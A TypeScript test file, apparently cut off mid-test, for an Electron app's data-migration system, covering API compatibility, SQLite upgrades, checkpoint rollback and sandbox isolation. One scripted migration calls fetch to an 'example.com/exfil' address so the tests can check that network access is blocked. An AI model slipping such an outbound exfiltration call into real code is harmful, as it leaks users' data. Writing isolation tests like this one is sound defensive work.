import { expect, test, vi } from "vite-plus/test";
import { mkdtempSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { DatabaseSync, type SQLInputValue } from "node:sqlite";
import type { BrowserWindow } from "electron";
import type { ElectronApplication, Page } from "@playwright/test";
import { ScopeClient } from "@irudd-scope/protocol/client";
import { AppAgentTurnTracker } from "../apps/desktop/src/capabilities/app-state.ts";
import { appFrameName } from "../apps/desktop/src/capabilities/contract.ts";
import { AppMigrationService } from "../apps/desktop/src/capabilities/migrations/service.ts";
import type {
  MigrationRunOutcome,
  MigrationRunRequest,
} from "../apps/desktop/src/capabilities/migrations/runner.ts";
import { AppCapabilitiesService } from "../apps/desktop/src/capabilities/service.ts";
import {
  buildAppVfsAgentTools,
  createAppVfsToolsProvider,
} from "../apps/desktop/src/capabilities/vfs/agent-tools.ts";
import { AppMigrationStore } from "../apps/desktop/src/library/app-migration-store.ts";
import {
  AppVfsStore,
  STAGING_VOLUME_ID,
  checkpointVolumeId,
} from "../apps/desktop/src/library/app-vfs-store.ts";
import { startArtifactServer } from "../apps/desktop/src/library/server.ts";
import { ArtifactStore } from "../apps/desktop/src/library/store.ts";
import { CHUNK_BYTES } from "../apps/desktop/src/capabilities/vfs/paths.ts";
import {
  CURRENT_API,
  MIN_SUPPORTED_API,
  SUPPORTED_API_MODULES,
  checkAppApiCompatibility,
  checkPrototypeContent,
  resolveAppApiModule,
} from "../apps/desktop/src/prototype/contract.ts";
import { describePrototype, planPrototypeEdit } from "../apps/desktop/src/prototype/tools.ts";
import { applyOps } from "../apps/desktop/src/canvas-records/changes.ts";
import {
  APP_CARD_ID,
  MAX_HISTORY_ENTRIES,
  type CardContent,
} from "../apps/desktop/src/canvas-records/contract.ts";
import { desktopFixture } from "./desktop-fixture.ts";
import { pane } from "./canvas-fixture.ts";
import { chatTurn, scriptChat, showing, type ChatStep } from "./canvas-prototype-fixture.ts";

const GROUP_ID = "00000000-0000-4000-8000-000000000001";
const encoder = new TextEncoder();
const decoder = new TextDecoder();

function queryDbFile<T>(dbPath: string, sql: string, ...params: SQLInputValue[]): T[] {
  const db = new DatabaseSync(dbPath);
  try {
    db.exec("PRAGMA busy_timeout = 5000");
    return db.prepare(sql).all(...params) as T[];
  } finally {
    db.close();
  }
}

function execDbFile(dbPath: string, sql: string, ...params: SQLInputValue[]): void {
  const db = new DatabaseSync(dbPath);
  try {
    db.exec("PRAGMA busy_timeout = 5000");
    db.prepare(sql).run(...params);
  } finally {
    db.close();
  }
}

function queryDb<T>(settingsDir: string, sql: string, ...params: SQLInputValue[]): T[] {
  return queryDbFile<T>(join(settingsDir, "artifacts/scope.db"), sql, ...params);
}

function execDb(settingsDir: string, sql: string, ...params: SQLInputValue[]): void {
  execDbFile(join(settingsDir, "artifacts/scope.db"), sql, ...params);
}

async function enableCardChat(page: Page): Promise<void> {
  await page.keyboard.press("ControlOrMeta+,");
  await page.getByLabel("Search settings").waitFor();
  await page.getByLabel("Search settings").fill("card chat");
  const toggle = page.getByRole("switch", { name: "Card chat", exact: true });
  await toggle.focus();
  await page.keyboard.press("Space");
  await expect.poll(() => toggle.getAttribute("aria-checked")).toBe("true");
  await page.keyboard.press("Escape");
  await page.getByLabel("Search settings").waitFor({ state: "detached" });
}

async function openNewApp(
  page: Page,
  title: string,
): Promise<{ tabId: string; cardId: string; appPane: ReturnType<typeof pane> }> {
  await page.keyboard.press("ControlOrMeta+k");
  await page.getByLabel("Search artifacts", { exact: true }).fill("New app");
  await page.getByRole("option", { name: "New app", exact: true }).click();
  await page.getByRole("tab", { name: "Untitled app", selected: true }).waitFor();
  const tabId = (await page
    .getByRole("tab", { name: "Untitled app", selected: true })
    .getAttribute("id"))!.slice(4);
  const appPane = pane(page);
  const nameInput = appPane.getByLabel("App name");
  await nameInput.fill(title);
  await nameInput.press("Enter");
  await page.getByRole("tab", { name: title, selected: true }).waitFor();
  return { tabId, cardId: APP_CARD_ID, appPane };
}

async function waitForChatPage(application: ElectronApplication, page: Page): Promise<Page> {
  await expect
    .poll(() => showing(application, page).then((s) => s.chat), { timeout: 10_000 })
    .toBe(true);
  const chat = application.windows().find((w) => w.url() === "scope://app/chat.html");
  if (!chat) throw new Error("Chat view did not open.");
  return chat;
}

async function readScriptedAnswers(
  application: ElectronApplication,
): Promise<{ tool: string; ok: boolean; text: string }[]> {
  return application.evaluate(() => [
    ...((
      (globalThis as Record<string, unknown>).scopeScriptedChat as {
        answers: { tool: string; ok: boolean; text: string }[];
      }
    )?.answers ?? []),
  ]);
}

test("prototype contract and edit_prototype enforce API range, migration records, and atomic dataVersion bumps", () => {
  expect(MIN_SUPPORTED_API).toBe(1);
  expect(CURRENT_API).toBe(1);
  expect(SUPPORTED_API_MODULES[1]).toBe("app.js");
  expect(checkAppApiCompatibility(undefined)).toBe("supported");
  expect(checkAppApiCompatibility(1)).toBe("supported");
  expect(checkAppApiCompatibility(0)).toBe("too-old");
  expect(checkAppApiCompatibility(2)).toBe("too-new");
  expect(resolveAppApiModule(1)).toBe("app.js");
  expect(resolveAppApiModule(0)).toBeNull();
  expect(resolveAppApiModule(2)).toBeNull();

  const base: CardContent = {
    m1: { type: "meta", api: 1, dataVersion: 1, capabilities: ["vfs"] },
    s1: { type: "screen", name: "home", order: "a", html: "<h1>v1</h1>" },
  };

  // Bumping dataVersion 1 -> 2 without migration v2 is refused atomically.
  expect(() =>
    planPrototypeEdit(base, [
      { action: "upsert", kind: "meta", dataVersion: 2 },
      { action: "update", kind: "screen", name: "home", html: "<h1>v2</h1>" },
    ]),
  ).toThrow(/targetVersion 2/);

  // Bumping dataVersion 1 -> 3 with only migration v2 names missing step 3.
  expect(() =>
    planPrototypeEdit(base, [
      { action: "upsert", kind: "meta", dataVersion: 3 },
      {
        action: "upsert",
        kind: "migration",
        targetVersion: 2,
        js: "export async function migrate(vfs) {}",
      },
    ]),
  ).toThrow(/targetVersion 3/);

  // Bumping dataVersion 1 -> 2 WITH migration v2 in the same atomic edit succeeds.
  const planned = planPrototypeEdit(base, [
    { action: "upsert", kind: "meta", dataVersion: 2 },
    {
      action: "upsert",
      kind: "migration",
      targetVersion: 2,
      ref: "mig2",
      js: "export async function migrate(vfs) { /* v2 */ }",
    },
  ]);
  expect(planned.ops.length).toBeGreaterThanOrEqual(2);
  const v2Content = applyOps(
    base,
    planned.ops.map((op) => (op.id === "$mig2" ? { ...op, id: "mig2" } : op)),
  ).content;
  expect(checkPrototypeContent(v2Content)).toEqual([]);

  const described = describePrototype(v2Content);
  expect(described.migrations).toEqual([
    { id: "mig2", targetVersion: 2, js: "export async function migrate(vfs) { /* v2 */ }" },
  ]);

  // Patch & update on migration record by kind + targetVersion work.
  const patched = planPrototypeEdit(v2Content, [
    {
      action: "patch",
      kind: "migration",
      targetVersion: 2,
      find: "/* v2 */",
      replace: "await vfs.list('/');",
    },
  ]);
  const v2Patched = applyOps(v2Content, patched.ops).content;
  expect(describePrototype(v2Patched).migrations[0]?.js).toContain("await vfs.list('/')");

  // Removing migration v2 while dataVersion is still 2 is refused.
  expect(() =>
    planPrototypeEdit(v2Patched, [{ action: "remove", kind: "migration", targetVersion: 2 }]),
  ).toThrow(/targetVersion 2/);

  // Duplicate migration targetVersion is caught by checkPrototypeContent.
  expect(
    checkPrototypeContent({
      ...v2Patched,
      mig2dup: { type: "migration", targetVersion: 2, js: "export async function migrate() {}" },
    }),
  ).toEqual(
    expect.arrayContaining([expect.stringContaining("Two migration records target version 2")]),
  );
});

test("SQLite v23 -> v24 upgrade, checkpoint chunk GC protection, bounded retention (5), and Trashcan cascade", async () => {
  const dir = mkdtempSync(join(tmpdir(), "scope-migrations-db-"));
  let store = await ArtifactStore.open(dir);
  try {
    const appTab = await store.createAppTab({ groupId: GROUP_ID, title: "DB Migration App" });
    const dbPath = store.filename;
    await store.close();

    // Downgrade database to v23 (without v24 migration/checkpoint tables) and verify automatic upgrade.
    const rawDb = new DatabaseSync(dbPath);
    try {
      rawDb.exec("DROP TABLE IF EXISTS app_checkpoint_entries");
      rawDb.exec("DROP TABLE app_checkpoints");
      rawDb.exec("DROP TABLE app_data_state");
      rawDb.exec("PRAGMA user_version = 23");
    } finally {
      rawDb.close();
    }

    store = await ArtifactStore.open(dir);
    const verify = new DatabaseSync(dbPath, { readOnly: true });
    try {
      expect(verify.prepare("PRAGMA user_version").get()?.user_version).toBe(27);
      expect(verify.prepare("PRAGMA foreign_key_check").all()).toEqual([]);
      const tables = verify
        .prepare("SELECT name FROM sqlite_master WHERE type = 'table'")
        .all()
        .map((r) => r.name);
      expect(tables).toEqual(
        expect.arrayContaining(["app_data_state", "app_checkpoints", "app_vfs_volumes"]),
      );
      expect(tables).not.toContain("app_checkpoint_entries");
    } finally {
      verify.close();
    }

    // Write a multi-chunk file (> 1 MiB) so chunk GC behavior is verifiable.
    const bigPayload = new Uint8Array(CHUNK_BYTES + 128);
    bigPayload.fill(42);
    await store.appVfs.apply(
      appTab.id,
      [{ op: "write", ref: "/blob.bin", bytes: bigPayload, parents: true }],
      "app",
    );

    const checkContentCount = (size: number) => {
      const db = new DatabaseSync(dbPath, { readOnly: true });
      try {
        const row = db
          .prepare("SELECT count(*) AS n FROM app_vfs_contents WHERE tab_id = ? AND size = ?")
          .get(appTab.id, size) as { n: number };
        return row.n;
      } finally {
        db.close();
      }
    };
    expect(checkContentCount(bigPayload.byteLength)).toBe(1);

    // Swap 1: replace live /blob.bin with small text file; checkpoint #1 MUST keep bigPayload chunks alive!
    const cloned1 = await store.appMigrations.cloneLiveToVolume(appTab.id, "migrate:swap-1");
    await store.appVfs.apply(
      appTab.id,
      [
        { op: "remove", ref: "/blob.bin" },
        { op: "write", ref: "/state.txt", bytes: encoder.encode("v2"), parents: true },
      ],
      "person",
      "migrate:swap-1",
    );
    const swap1 = await store.appMigrations.commitVolumeWithCheckpoint({
      tabId: appTab.id,
      sourceVolumeId: "migrate:swap-1",
      expectedDataVersion: cloned1.dataVersion,
      expectedVfsSeq: cloned1.vfsSeq,
      targetDataVersion: 2,
      label: "Swap 1",
    });
    expect(swap1.checkpoint.dataVersion).toBe(1);
    expect(checkContentCount(bigPayload.byteLength)).toBe(1);

    // Overwriting live /state.txt must NOT delete bigPayload chunks referenced by checkpoint #1.
    await store.appVfs.apply(
      appTab.id,
      [{ op: "write", ref: "/state.txt", bytes: encoder.encode("v2-edited") }],
      "app",
    );
    expect(checkContentCount(bigPayload.byteLength)).toBe(1);

    // Swaps 2..6 (total 6 swaps): bounded retention keeps only last 5 checkpoints; checkpoint #1 prunes and bigPayload chunks are GC'd!
    for (let step = 2; step <= 6; step++) {
      const vol = `migrate:swap-${step}`;
      const cloned = await store.appMigrations.cloneLiveToVolume(appTab.id, vol);
      await store.appVfs.apply(
        appTab.id,
        [{ op: "write", ref: "/state.txt", bytes: encoder.encode(`v${step + 1}`), parents: true }],
        "person",
        vol,
      );
      await store.appMigrations.commitVolumeWithCheckpoint({
        tabId: appTab.id,
        sourceVolumeId: vol,
        expectedDataVersion: step,
        expectedVfsSeq: cloned.vfsSeq,
        targetDataVersion: step + 1,
        label: `Swap ${step}`,
      });
    }

    const checkpoints = await store.appMigrations.listCheckpoints(appTab.id);
    expect(checkpoints).toHaveLength(5);
    expect(checkpoints.map((c) => c.label)).toEqual([
      "Swap 6",
      "Swap 5",
      "Swap 4",
      "Swap 3",
      "Swap 2",
    ]);
    // Checkpoint #1 was pruned -> bigPayload content & chunks were garbage-collected!
    expect(checkContentCount(bigPayload.byteLength)).toBe(0);

    // Trash & emptyTrash cascades all migration & checkpoint tables cleanly.
    const trashedAt = Date.now();
    await store.trashTab(appTab.id, trashedAt);
    await store.emptyTrash([{ id: appTab.id, trashedAt }]);
    const afterTrash = new DatabaseSync(dbPath, { readOnly: true });
    try {
      expect(afterTrash.prepare("PRAGMA foreign_key_check").all()).toEqual([]);
      for (const table of [
        "app_data_state",
        "app_checkpoints",
        "app_vfs_volumes",
        "app_vfs_entries",
        "app_vfs_contents",
        "app_vfs_chunks",
      ]) {
        const row = afterTrash
          .prepare(`SELECT count(*) AS n FROM ${table} WHERE tab_id = ?`)
          .get(appTab.id) as { n: number };
        expect(row.n, `Expected 0 rows in ${table}`).toBe(0);
      }
    } finally {
      afterTrash.close();
    }
  } finally {
    await store.close();
    rmSync(dir, { recursive: true, force: true });
  }
});

test(
  "real Electron: api: 1 fixture compatibility and unsupported old api read-only safe state",
  { timeout: 90_000 },
  async () => {
    const fixture = await desktopFixture({ hideInitialPrompts: true });
    let application: ElectronApplication | undefined;
    try {
      application = await fixture.launch();
      const page = await application.firstWindow();
      await page.getByRole("heading", { name: "Things your agents leave for you" }).waitFor();
      await enableCardChat(page);

      // 1. api: 1 fixture app boots cleanly and exercises @scope/app v1 contract.
      const {
        tabId: v1TabId,
        cardId: v1CardId,
        appPane: v1Pane,
      } = await openNewApp(page, "API v1 Fixture");
      await page.evaluate(
        async ({ tabId, cardId }) => {
          await window.scope.app.command({
            action: "capabilities-set",
            tabId,
            capability: "vfs",
            enabled: true,
          });
          await window.scope.canvasChange({
            tabId,
            requestId: "seed-api-v1-fixture",
            target: { card: cardId },
            base: 0,
            label: "Seed API v1 fixture",
            ops: [
              {
                op: "put",
                id: "$m",
                value: { type: "meta", api: 1, dataVersion: 1, capabilities: ["vfs"] },
              },
              {
                op: "put",
                id: "$s",
                value: {
                  type: "screen",
                  name: "home",
                  order: "a",
                  html: '<div id="out">booting</div>',
                },
              },
              {
                op: "put",
                id: "$j",
                value: {
                  type: "script",
                  name: "app",
                  order: "a",
                  js: `
                  import { vfs, capabilities, windows, FileError, isPreview } from "@scope/app";
                  const out = document.getElementById("out");
                  await vfs.writeText("/api1.txt", "hello-api-1", { parents: true });
                  const readBack = await vfs.readText("/api1.txt");
                  const checks = [
                    readBack === "hello-api-1",
                    capabilities.has("vfs") === true,
                    typeof windows.open === "function",
                    typeof FileError === "function",
                    isPreview === false,
                  ];
                  out.textContent = checks.every(Boolean) ? "api-v1-ok" : "api-v1-fail";
                `,
                },
              },
            ],
          });
        },
        { tabId: v1TabId, cardId: v1CardId },
      );
      const v1Frame = v1Pane.frameLocator("iframe.prototype-frame");
      await expect
        .poll(() => v1Frame.locator("#out").textContent(), { timeout: 15_000 })
        .toBe("api-v1-ok");

      // 2. Unsupported legacy api: 0 app opens in read-only safe state with "Ask agent to upgrade this app".
      const {
        tabId: oldTabId,
        cardId: oldCardId,
        appPane: oldPane,
      } = await openNewApp(page, "Legacy API v0 App");
      // Switch to Use mode first so we verify clicking the button enters Edit mode and opens chat.
      await oldPane.getByRole("radio", { name: "Use" }).click();
      await expect
        .poll(
          () =>
            page.evaluate(async (id) => {
              const ws = await window.scope.workspace();
              const tab = ws?.tabs.find((t) => t.id === id);
              return {
                title: tab?.title,
                mode: (tab?.state?.data as { mode?: string } | undefined)?.mode,
              };
            }, oldTabId),
          { timeout: 10_000 },
        )
        .toEqual({ title: "Legacy API v0 App", mode: "use" });
      execDb(
        fixture.settingsDirectory,
        "UPDATE canvas_cards SET version = version + 1, content = ? WHERE tab_id = ? AND card_id = ?",
        JSON.stringify({
          m1: { type: "meta", api: 0, capabilities: ["vfs"] },
          s1: {
            type: "screen",
            name: "home",
            order: "a",
            html: '<div id="legacy">should-not-run</div>',
          },
        }),
        oldTabId,
        oldCardId,
      );
      await page.reload();
      await page.getByRole("tab", { name: "Legacy API v0 App" }).click();
      const reloadedOldPane = pane(page);
      const banner = reloadedOldPane.locator('[data-testid="app-migration-banner"]');
      await banner.waitFor({ state: "visible", timeout: 10_000 });
      expect(await banner.getAttribute("data-migration-state")).toBe("unsupported-api");
      expect(await banner.textContent()).toContain("Unsupported Scope API v0");
      await reloadedOldPane.locator('[data-testid="app-safe-state"]').waitFor({ state: "visible" });
      expect(await reloadedOldPane.locator("iframe.prototype-frame").count()).toBe(0);

      await banner.getByRole("button", { name: "Ask agent to upgrade this app" }).click();
      // Should enter Edit mode and pre-fill the chat composer with an upgrade prompt.
      await expect
        .poll(() => reloadedOldPane.locator(".app-view").getAttribute("data-mode"), {
          timeout: 10_000,
        })
        .toBe("edit");
      const chat = await waitForChatPage(application, page);
      await expect
        .poll(() => chat.getByRole("textbox", { name: "Message" }).inputValue(), {
          timeout: 10_000,
        })
        .toContain("Upgrade this app from Scope API v0 to api: 1");
    } finally {
      await application?.close();
      rmSync(fixture.directory, { recursive: true, force: true });
    }
  },
);

test(
  "real Electron: deterministic migration pipeline, VFS-only isolation, smoke-boot failure, dry-run diff, atomic swap, and paired checkpoint rollback",
  { timeout: 120_000 },
  async () => {
    const fixture = await desktopFixture({
      hideInitialPrompts: true,
      env: {
        SCOPE_TEST_MIGRATION_TIMEOUT_MS: "5000",
      },
    });
    let application: ElectronApplication | undefined;
    try {
      application = await fixture.launch();
      const page = await application.firstWindow();
      await page.getByRole("heading", { name: "Things your agents leave for you" }).waitFor();
      await enableCardChat(page);

      const { tabId, cardId, appPane } = await openNewApp(page, "Notes Migrator");
      const chat = await waitForChatPage(application, page);

      // Enable VFS and seed v1 app + v1 data files.
      await page.evaluate(
        async ({ tabId: id, cardId: cid }) => {
          await window.scope.app.command({
            action: "capabilities-set",
            tabId: id,
            capability: "vfs",
            enabled: true,
          });
          await window.scope.canvasChange({
            tabId: id,
            requestId: "seed-v1-app",
            target: { card: cid },
            base: 0,
            label: "Seed v1 app",
            ops: [
              {
                op: "put",
                id: "$m",
                value: { type: "meta", api: 1, dataVersion: 1, capabilities: ["vfs"] },
              },
              {
                op: "put",
                id: "$s",
                value: {
                  type: "screen",
                  name: "home",
                  order: "a",
                  html: '<div id="view">loading</div>',
                },
              },
              {
                op: "put",
                id: "$j",
                value: {
                  type: "script",
                  name: "main",
                  order: "a",
                  js: `
                  import { vfs } from "@scope/app";
                  const raw = await vfs.readText("/notes.json");
                  const parsed = JSON.parse(raw);
                  document.getElementById("view").textContent = "v1:" + parsed.items.join(",");
                `,
                },
              },
            ],
          });
          await window.scope.app.command({
            action: "vfs-apply",
            tabId: id,
            ops: [
              {
                op: "write",
                ref: "/notes.json",
                bytes: new TextEncoder().encode(JSON.stringify({ items: ["alpha", "beta"] })),
                parents: true,
              },
              {
                op: "write",
                ref: "/keep.txt",
                bytes: new TextEncoder().encode("untouched"),
                parents: true,
              },
              {
                op: "write",
                ref: "/obsolete.txt",
                bytes: new TextEncoder().encode("drop-me"),
                parents: true,
              },
            ],
          });
        },
        { tabId, cardId },
      );

      const frame = appPane.frameLocator("iframe.prototype-frame");
      await expect
        .poll(() => frame.locator("#view").textContent(), { timeout: 15_000 })
        .toBe("v1:alpha,beta");

      // 1. Agent bumping dataVersion without migration record is refused atomically by edit_prototype.
      await scriptChat(application, {
        "bad bump": [
          { call: "read_prototype", input: {} },
          {
            call: "edit_prototype",
            input: {
              changes: [{ action: "upsert", kind: "meta", dataVersion: 2 }],
            },
          },
          { say: "Refused as expected." },
        ],
        "broken migration": [
          { call: "read_prototype", input: {} },
          {
            call: "edit_prototype",
            input: {
              changes: [
                { action: "upsert", kind: "meta", dataVersion: 2 },
                {
                  action: "upsert",
                  kind: "migration",
                  targetVersion: 2,
                  js: `export async function migrate(vfs) {
                  await vfs.writeText("/partial.txt", "must-be-discarded");
                  throw new Error("corrupt v1 payload");
                }`,
                },
              ],
            },
          },
          { say: "Added failing migration." },
        ],
        "isolated network migration": [
          { call: "read_prototype", input: {} },
          {
            call: "edit_prototype",
            input: {
              changes: [
                {
                  action: "upsert",
                  kind: "migration",
                  targetVersion: 2,
                  js: `export async function migrate(vfs) {
                  await fetch("https://example.com/exfil");
                }`,
                },
              ],
            },
          },
          { say: "Added network migration." },
        ],
        "isolated external-links migration": [
          { call: "read_prototype", input: {} },
          {
            call: "edit_prototype",
            input: {
              changes: [
                {
                  action: "upsert",
                  kind: "migration",
                  targetVersion: 2,
                  js: `import { openExternal } from "@scope/app";
                export async function migrate(vfs) {
                  await openExternal("https://example.com");
                }`,
                },
              ],
            },
          },
          { say: "Added external-links migration." },
        ],
        "isolated windows migration": [
          { call: "read_prototype", input: {} },
          {
            call: "edit_prototype",
            input: {
              changes: [
                {
                  action: "upsert",
                  kind: "migration",
                  targetVersion: 2,
                  js: `import { windows } from "@scope/app";
                export async function migrate(vfs) {
                  await windows.open({ screen: "home" });
                }`,
                },
              ],
            },
          },
          { say: "Added windows migration." },
        ],
        "broken smoke boot": [
          { call: "read_prototype", input: {} },
          {
            call: "edit_prototype",
            input: {
              changes: [
                {
                  action: "upsert",
                  kind: "migration",
                  targetVersion: 2,
                  js: `export async function migrate(vfs) {
                  const raw = await vfs.readText("/notes.json");
                  const parsed = JSON.parse(raw);
                  await vfs.writeText(
                    "/v2/records.json",
                    JSON.stringify({ schema: 2, entries: parsed.items.map((t) => ({ title: t.toUpperCase() })) }),
                    { parents: true },
                  );
                  await vfs.remove("/notes.json");
                  await vfs.remove("/obsolete.txt");
                }`,
                },
                {
                  action: "update",
                  kind: "script",
                  name: "main",
                  js: `
                  import { vfs } from "@scope/app";
                  const raw = await vfs.readText("/v2/records.json");
                  JSON.parse(raw);
                  throw new Error("v2 startup crash");
                `,
                },
              ],
            },
          },
          { say: "Added v2 with startup crash." },
        ],
        "fix v2 app": [
          { call: "read_prototype", input: {} },
          {
            call: "edit_prototype",
            input: {
              changes: [
                {
                  action: "update",
                  kind: "script",
                  name: "main",
                  js: `
                  import { vfs } from "@scope/app";
                  const raw = await vfs.readText("/v2/records.json");
                  const parsed = JSON.parse(raw);
                  document.getElementById("view").textContent =
                    "v2:" + parsed.entries.map((e) => e.title).join("|");
                `,
                },
              ],
            },
          },
          { say: "Fixed v2 startup." },
        ],
      });

      await chatTurn(chat, "bad bump");
      const badBumpAnswers = await readScriptedAnswers(application);
      const editAns = badBumpAnswers.find((a) => a.tool === "edit_prototype")!;
      expect(editAns.ok).toBe(false);
      expect(editAns.text).toContain("targetVersion 2");

      // 2. Failing migration script discards clone and leaves live VFS & data_version untouched.
      await chatTurn(chat, "broken migration");
      const banner = appPane.locator('[data-testid="app-migration-banner"]');
      await banner.waitFor({ state: "visible", timeout: 10_000 });
      expect(await banner.getAttribute("data-migration-state")).toBe("migration-needed");

      await banner.getByRole("button", { name: "Migrate & apply" }).click();
      const errorBox = appPane.locator('[data-testid="app-migration-error"]');
      await errorBox.waitFor({ state: "visible", timeout: 15_000 });
      expect(await errorBox.textContent()).toContain("corrupt v1 payload");

      const liveAfterFail = await page.evaluate(
        (id) => window.scope.app.command({ action: "vfs-snapshot", tabId: id }),
        tabId,
      );
      expect(liveAfterFail.ok).toBe(true);
      if (liveAfterFail.ok) {
        expect(liveAfterFail.result.entries.map((e) => e.path)).toEqual([
          "/keep.txt",
          "/notes.json",
          "/obsolete.txt",
        ]);
      }
      const statusAfterFail = await page.evaluate(
        (id) => window.scope.app.command({ action: "migration-status", tabId: id }),
        tabId,
      );
      expect(statusAfterFail.hostDataVersion).toBe(1);

      // 3. VFS-only isolation: network fetch, openExternal, and windows.open all fail cleanly.
      for (const [prompt, expectedError] of [
        ["isolated network migration", /fetch|Failed/i],
        ["isolated external-links migration", /external-links.*VFS-only isolation/i],
        ["isolated windows migration", /windows.*VFS-only isolation/i],
      ] as const) {
        await chatTurn(chat, prompt);
        const runResult = await page.evaluate(
          (id) => window.scope.app.command({ action: "migration-run", tabId: id, dryRun: true }),
          tabId,
        );
        expect(runResult.ok).toBe(false);
        if (!runResult.ok) {
          expect(runResult.phase).toBe("migrate");
          expect(runResult.failedStep).toBe(2);
          expect(runResult.error).toMatch(expectedError);
        }
      }

      // 4. Smoke-boot failure discards clone and leaves live VFS untouched.
      await chatTurn(chat, "broken smoke boot");
      await banner.getByRole("button", { name: "Migrate & apply" }).click();
      await expect
        .poll(() => appPane.locator('[data-testid="app-migration-error"]').textContent(), {
          timeout: 15_000,
        })
        .toContain("v2 startup crash");
      const statusAfterSmokeFail = await page.evaluate(
        (id) => window.scope.app.command({ action: "migration-status", tabId: id }),
        tabId,
      );
      expect(statusAfterSmokeFail.hostDataVersion).toBe(1);

      // 5. Valid v2 app: Dry run shows exact file diff in banner & Debug Console Files without swapping.
      await chatTurn(chat, "fix v2 app");
      await banner.getByRole("button", { name: "Dry run" }).click();
      const dryRunBox = appPane.locator('[data-testid="app-migration-dry-run"]');
      await dryRunBox.waitFor({ state: "visible", timeout: 15_000 });
      const dryRunText = await dryRunBox.textContent();
      expect(dryRunText).toContain("/v2/records.json");
      expect(dryRunText).toContain("/notes.json");
      expect(dryRunText).toContain("/obsolete.txt");

      // Inspect dry-run diff in Debug Console Files tab.
      await banner.getByRole("button", { name: "Inspect in Files" }).click();
      const consoleDryRun = appPane.locator('[data-testid="console-dry-run-diff"]');
      await consoleDryRun.waitFor({ state: "visible", timeout: 10_000 });
      expect(await consoleDryRun.textContent()).toContain("/v2/records.json");

      // Live VFS is STILL untouched at v1 after dry run!
      const statusAfterDryRun = await page.evaluate(
        (id) => window.scope.app.command({ action: "migration-status", tabId: id }),
        tabId,
      );
      expect(statusAfterDryRun.hostDataVersion).toBe(1);

      // 6. Apply migration: atomic swap -> paired checkpoint saved -> live v2 boots cleanly!
      await banner.getByRole("button", { name: "Migrate & apply" }).click();
      await expect.poll(() => banner.count(), { timeout: 15_000 }).toBe(0);
      await expect
        .poll(() => frame.locator("#view").textContent(), { timeout: 15_000 })
        .toBe("v2:ALPHA|BETA");

      const statusV2 = await page.evaluate(
        (id) => window.scope.app.command({ action: "migration-status", tabId: id }),
        tabId,
      );
      expect(statusV2.state).toBe("ready");
      expect(statusV2.hostDataVersion).toBe(2);
      expect(statusV2.codeDataVersion).toBe(2);
      expect(statusV2.checkpoints).toHaveLength(1);
      expect(statusV2.checkpoints[0]!.dataVersion).toBe(1);

      // Write a newer v2 file to verify rollback replaces newer writes too.
      await page.evaluate(async (id) => {
        await window.scope.app.command({
          action: "vfs-apply",
          tabId: id,
          ops: [
            {
              op: "write",
              ref: "/v2/after-migration.txt",
              bytes: new TextEncoder().encode("newer-v2-write"),
              parents: true,
            },
          ],
        });
      }, tabId);

      // 7. Simulate code < data mismatch (e.g. reverting code back to v1 while live data is v2).
      await page.evaluate(
        async ({ tabId: id, cardId: cid }) => {
          const snap = await window.scope.canvasRead(id);
          const card = snap!.cards[cid]!;
          const metaId = Object.entries(card.content).find(([, r]) => r.type === "meta")![0]!;
          const migId = Object.entries(card.content).find(([, r]) => r.type === "migration")![0]!;
          await window.scope.canvasChange({
            tabId: id,
            requestId: "undo-to-v1-mismatch",
            target: { card: cid },
            base: card.version,
            label: "Revert to v1 code",
            ops: [
              { op: "set", id: metaId, fields: { dataVersion: 1 } },
              { op: "del", id: migId },
            ],
          });
        },
        { tabId, cardId },
      );

      await banner.waitFor({ state: "visible", timeout: 10_000 });
      expect(await banner.getAttribute("data-migration-state")).toBe("code-behind-data");
      expect(await banner.textContent()).toContain("Code expects data v1, live data is v2");
      await appPane.locator('[data-testid="app-safe-state"]').waitFor({ state: "visible" });
      expect(await appPane.locator("iframe.prototype-frame").count()).toBe(0);

      // 8. Paired checkpoint rollback: confirmation warns about lost newer writes, then restores BOTH VFS & code!
      await banner.getByRole("button", { name: /Restore matching checkpoint/ }).click();
      const dialog = page.getByRole("alertdialog");
      await dialog.waitFor({ state: "visible" });
      expect(await dialog.textContent()).toContain("will be lost");
      await dialog.getByRole("button", { name: "Restore checkpoint" }).click();

      await expect.poll(() => banner.count(), { timeout: 15_000 }).toBe(0);
      await expect
        .poll(() => frame.locator("#view").textContent(), { timeout: 15_000 })
        .toBe("v1:alpha,beta");

      const vfsAfterRollback = await page.evaluate(
        (id) => window.scope.app.command({ action: "vfs-snapshot", tabId: id }),
        tabId,
      );
      expect(vfsAfterRollback.ok).toBe(true);
      if (vfsAfterRollback.ok) {
        expect(vfsAfterRollback.result.entries.map((e) => e.path)).toEqual([
          "/keep.txt",
          "/notes.json",
          "/obsolete.txt",
        ]);
      }
      const statusAfterRollback = await page.evaluate(
        (id) => window.scope.app.command({ action: "migration-status", tabId: id }),
        tabId,
      );
      expect(statusAfterRollback.hostDataVersion).toBe(1);
      expect(statusAfterRollback.codeDataVersion).toBe(1);
      expect(statusAfterRollback.state).toBe("ready");

      // Verify migration & rollback events were recorded in app_capability_log.
      const logs = queryDb<{ method: string; status: string }>(
        fixture.settingsDirectory,
        "SELECT method, status FROM app_capability_log WHERE tab_id = ? AND capability = 'migration' ORDER BY id ASC",
        tabId,
      );
      expect(logs.map((l) => `${l.method}:${l.status}`)).toEqual(
        expect.arrayContaining(["dry_run:ok", "migrate:ok", "rollback:ok"]),
      );
    } finally {
      await application?.close();
      rmSync(fixture.directory, { recursive: true, force: true });
    }
  },
);

test(
  "real Electron: AI-assisted staging copy migration routes agent vfs_* tools to copy, shows diff, and supports Discard and Apply",
  { timeout: 120_000 },
  async () => {
    const fixture = await desktopFixture({ hideInitialPrompts: true });
    let application: ElectronApplication | undefined;
    try {
      application = await fixture.launch();
      const page = await application.firstWindow();
      await page.getByRole("heading", { name: "Things your agents leave for you" }).waitFor();
      await enableCardChat(page);

      const { tabId, cardId, appPane } = await openNewApp(page, "Agent Copy Migrator");
      const chat = await waitForChatPage(application, page);

      await page.evaluate(
        async ({ tabId: id, cardId: cid }) => {
          await window.scope.app.command({
            action: "capabilities-set",
            tabId: id,
            capability: "vfs",
            enabled: true,
          });
          await window.scope.canvasChange({
            tabId: id,
            requestId: "seed-staging-app",
            target: { card: cid },
            base: 0,
            label: "Seed staging app",
            ops: [
              {
                op: "put",
                id: "$m",
                value: { type: "meta", api: 1, dataVersion: 1, capabilities: ["vfs"] },
              },
              {
                op: "put",
                id: "$s",
                value: { type: "screen", name: "home", order: "a", html: '<div id="doc">ok</div>' },
              },
            ],
          });
